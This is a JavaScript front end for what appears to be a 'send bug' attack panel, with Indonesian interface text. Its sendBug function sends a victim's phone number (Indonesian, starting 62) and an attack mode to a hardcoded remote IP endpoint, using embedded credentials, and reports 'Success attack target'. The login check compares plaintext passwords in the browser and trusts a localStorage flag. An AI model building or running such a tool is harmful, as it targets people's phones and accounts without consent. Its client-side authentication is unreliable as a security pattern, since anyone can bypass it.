document.addEventListener('DOMContentLoaded', () => {
    const loader = document.querySelector('.loader-wrapper');
    setTimeout(() => {
        loader.style.opacity = '0';
        loader.style.pointerEvents = 'none';
    }, 1200);
});
async function login() {
  const u = document.getElementById('username').value.trim();
  const p = document.getElementById('password').value.trim();
  const err = document.getElementById('errorMsg');

  try {
    const res = await fetch('users.json');
    const users = await res.json();
    const found = users.find(x => x.username === u && x.password === p);
    if (found) {
      localStorage.setItem('loggedIn', 'true');
      showMenu();
    } else {
      err.textContent = '❌ Username atau password salah!';
    }
  } catch {
    err.textContent = '❗ Gagal membaca file users.json!';
  }
}

function showMenu() {
  document.getElementById('loginPage').classList.add('hidden');
  document.getElementById('menuPage').classList.remove('hidden');
  document.getElementById('logoutBtn').classList.remove('hidden');
  document.getElementById('bottomLinks').classList.remove('hidden');
}

function logout() {
  localStorage.removeItem('loggedIn');
  location.reload();
}

async function sendBug(mode) {
  const target = document.getElementById('target').value.trim();
  if (!target.startsWith('62')) return alert('Nomor harus diawali 62xxxx');

  try {
    const res = await fetch(`http://170.64.161.133:1905/execution?target=${target}&mode=${mode}&username=Bancet&key=W4BT`);
    if (res.ok) alert(`✅ Success attack target: ${target} [${mode}]`);
    else alert('❌ Gagal kirim bug!');
  } catch {
    alert('❌ Error mengirim bug!');
  }
}

window.onload = () => {
  if (localStorage.getItem('loggedIn') === 'true') {
    showMenu();
  }
};
